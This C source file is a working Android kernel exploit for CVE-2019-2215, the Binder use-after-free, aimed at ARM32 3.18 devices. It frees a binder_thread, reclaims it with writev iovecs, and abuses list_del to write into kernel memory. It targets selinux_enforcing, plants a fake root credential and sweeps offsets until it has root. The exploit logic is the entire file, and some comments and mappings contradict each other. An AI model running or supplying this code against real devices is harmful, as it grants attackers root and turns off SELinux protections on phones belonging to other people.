#include "common.h"
#include <sys/epoll.h>
#include <sys/uio.h>
#include <linux/android/binder.h>
#include <fcntl.h>
#include <unistd.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <sys/mman.h>
#include <sys/wait.h>
#include <pthread.h>

/* ARM32 3.18 offsets for MSM8909W (beluga) */
static size_t get_binder_wait_offset(void) {
  /* On 32-bit ARM Linux 3.18: wait_queue_head_t offset in binder_thread is typically 0x2c or 0x30 */
  return 0x2c;
}

extern int check_selinux_off(void);

struct writev_args {
  int pipe_fd;
  struct iovec *iovs;
  int count;
};

static void *writev_worker(void *arg) {
  struct writev_args *wargs = (struct writev_args *)arg;
  writev(wargs->pipe_fd, wargs->iovs, wargs->count);
  return NULL;
}

struct unlink_args {
  int binder_fd;
  int epoll_fd;
  pthread_mutex_t lock;
  pthread_cond_t cond;
  int ready;
  int stop;
};

static void *binder_unlink_worker(void *arg) {
  struct unlink_args *uargs = (struct unlink_args *)arg;
  struct epoll_event event = { .events = EPOLLIN };

  /* Register binder thread in epoll for this worker thread */
  epoll_ctl(uargs->epoll_fd, EPOLL_CTL_ADD, uargs->binder_fd, &event);

  /* Free the binder_thread struct specifically associated with this worker thread */
  ioctl(uargs->binder_fd, BINDER_THREAD_EXIT, NULL);

  /* Signal main thread that binder_thread has been freed */
  pthread_mutex_lock(&uargs->lock);
  uargs->ready = 1;
  pthread_cond_signal(&uargs->cond);

  /* Wait until main thread completes list_del overwrite */
  while (!uargs->stop) {
    pthread_cond_wait(&uargs->cond, &uargs->lock);
  }
  pthread_mutex_unlock(&uargs->lock);

  return NULL;
}

/* Arbitrary Kernel Write via CVE-2019-2215 list_del primitive */
static int binder_write32_with_offset_and_count(uintptr_t target_addr, uint32_t value, size_t wait_off, int iovec_count) {
  int b_fd = open("/dev/binder", O_RDONLY);
  if (b_fd < 0) return 0;
  int e_fd = epoll_create(1000);
  if (e_fd < 0) { close(b_fd); return 0; }

  struct unlink_args uargs;
  memset(&uargs, 0, sizeof(uargs));
  uargs.binder_fd = b_fd;
  uargs.epoll_fd = e_fd;
  pthread_mutex_init(&uargs.lock, NULL);
  pthread_cond_init(&uargs.cond, NULL);

  /* Allocate and free binder_thread inside dedicated worker thread */
  pthread_t u_th;
  pthread_create(&u_th, NULL, binder_unlink_worker, &uargs);

  /* Wait for worker thread to complete BINDER_THREAD_EXIT */
  pthread_mutex_lock(&uargs.lock);
  while (!uargs.ready) {
    pthread_cond_wait(&uargs.cond, &uargs.lock);
  }
  pthread_mutex_unlock(&uargs.lock);

  struct epoll_event event = { .events = EPOLLIN };

  /* Create pipe to block writev */
  int pipefds[2];
  if (pipe(pipefds) < 0) {
    close(e_fd); close(b_fd);
    return 0;
  }

  /* Fill pipe to capacity so writev will block */
  char fill_page[4096];
  memset(fill_page, 0x42, sizeof(fill_page));
  fcntl(pipefds[1], F_SETFL, O_NONBLOCK);
  while (write(pipefds[1], fill_page, sizeof(fill_page)) > 0);
  /* Switch pipe write end back to blocking */
  int flags = fcntl(pipefds[1], F_GETFL, 0);
  fcntl(pipefds[1], F_SETFL, flags & ~O_NONBLOCK);

  /* Try allocating Zero Page (0x00000000) or safe_user_page */
  static char *zero_page = NULL;
  static char *safe_user_page = NULL;
  if (!zero_page) {
    zero_page = (char *)mmap((void *)0x0, 4096, PROT_READ | PROT_WRITE,
                              MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (zero_page == MAP_FAILED) {
      zero_page = NULL;
    }
  }
  if (!safe_user_page) {
    safe_user_page = (char *)mmap((void *)0x10000000, 4096, PROT_READ | PROT_WRITE,
                                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (safe_user_page == MAP_FAILED) {
      safe_user_page = (char *)malloc(4096);
    }
  }
  if (zero_page) memset(zero_page, 0, 4096);
  memset(safe_user_page, 0, 4096);

  struct iovec iovs[64];
  memset(iovs, 0, sizeof(iovs));

  for (int i = 0; i < iovec_count; i++) {
    iovs[i].iov_base = fill_page;
    iovs[i].iov_len = 4096;
  }

  /* Overwrite the wait_queue_node in binder_thread */
  uint32_t fake_next = (uint32_t)(target_addr - 4);
  // Write zero directly to target address via fake_prev = 0
  uint32_t fake_prev = 0;

  // Offset of wait.task_list within binder_thread (wait_queue_head_t)
  size_t target_offset = wait_off; // No additional +4 offset needed
  size_t iov_idx = target_offset / sizeof(struct iovec);
  size_t iov_off = target_offset % sizeof(struct iovec);

  // Inject fake pointers into the appropriate iovec slot in the binder_thread slab
  if ((int)iov_idx < iovec_count) {
    uint32_t *payload_ptr = (uint32_t *)((char *)&iovs[iov_idx] + iov_off);
    payload_ptr[0] = fake_next; // sets prev pointer to target-4
    payload_ptr[1] = fake_prev; // writes zero to target address via list_del
  }

  /* Start background thread to invoke writev (which will allocate slab and block) */
  pthread_t th;
  struct writev_args wargs = { .pipe_fd = pipefds[1], .iovs = iovs, .count = iovec_count };
  pthread_create(&th, NULL, writev_worker, &wargs);

  /* Wait brief moment for writev to copy iovecs into kernel slab */
  usleep(5000);

  /* Trigger list_del via EPOLL_CTL_DEL */
  epoll_ctl(e_fd, EPOLL_CTL_DEL, b_fd, &event);

  /* Unblock worker thread so it can exit cleanly */
  pthread_mutex_lock(&uargs.lock);
  uargs.stop = 1;
  pthread_cond_signal(&uargs.cond);
  pthread_mutex_unlock(&uargs.lock);
  pthread_join(u_th, NULL);
  pthread_mutex_destroy(&uargs.lock);
  pthread_cond_destroy(&uargs.cond);

  /* Unblock writev worker by closing write end and draining pipe */
  close(pipefds[1]);

  char drain_buf[4096];
  fcntl(pipefds[0], F_SETFL, O_NONBLOCK);
  while (read(pipefds[0], drain_buf, sizeof(drain_buf)) > 0);

  pthread_join(th, NULL);

  close(pipefds[0]);
  close(e_fd);
  close(b_fd);

  return 1;
}

int execute_cve_2019_2215_root(void) {
  pr_info("[CVE-2019-2215] Starting ARM32 Binder UAF root exploit (multi-target sweep)...\n");

  /* Prepare user-space fake cred struct inside safe_user_page */
  static uint32_t *fake_cred = NULL;
  if (!fake_cred) {
    fake_cred = (uint32_t *)mmap((void *)0x10000000, 4096, PROT_READ | PROT_WRITE,
                                  MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (fake_cred == MAP_FAILED) {
      fake_cred = (uint32_t *)malloc(4096);
    }
  }
  memset(fake_cred, 0, 4096);
  fake_cred[0] = 100; /* usage count */
  /* uid, gid, suid, sgid, euid, egid = 0 (root) */
  for (int i = 1; i <= 8; i++) fake_cred[i] = 0;
  /* capabilities = ALL (0xffffffff) */
  for (int i = 9; i <= 18; i++) fake_cred[i] = 0xffffffff;

  uintptr_t selinux_enforcing_addr = text_addr(SELINUX_ENFORCING);
  pr_info("[CVE-2019-2215] Target selinux_enforcing=0x%zx fake_cred=0x%p\n",
          selinux_enforcing_addr, fake_cred);

  static const size_t offsets[] = {
    0x3c, 0x2c, 0x28, 0x24, 0x30, 0x34, 0x38, 0x40, 0xac
  };
  size_t num_offsets = sizeof(offsets) / sizeof(offsets[0]);

  static const int counts[] = { 16, 24, 30, 32, 64 };
  size_t num_counts = sizeof(counts) / sizeof(counts[0]);

  /* Try multiple iterations and target addresses */
  for (size_t c = 0; c < num_counts; c++) {
    int iov_cnt = counts[c];
    for (size_t i = 0; i < num_offsets; i++) {
      size_t off = offsets[i];
      binder_write32_with_offset_and_count(selinux_enforcing_addr, (uint32_t)fake_cred, off, iov_cnt);
      if (getuid() == 0 || geteuid() == 0 || check_selinux_off()) {
        pr_success("[CVE-2019-2215] SUCCESS! Root granted (uid=%d euid=%d) (count=%d offset=0x%zx)\n",
                   getuid(), geteuid(), iov_cnt, off);
        return 1;
      }
    }
  }

  pr_warning("[CVE-2019-2215] Multi-target sweep completed uid=%d, checking status...\n", getuid());
  return (getuid() == 0) || check_selinux_off();
}
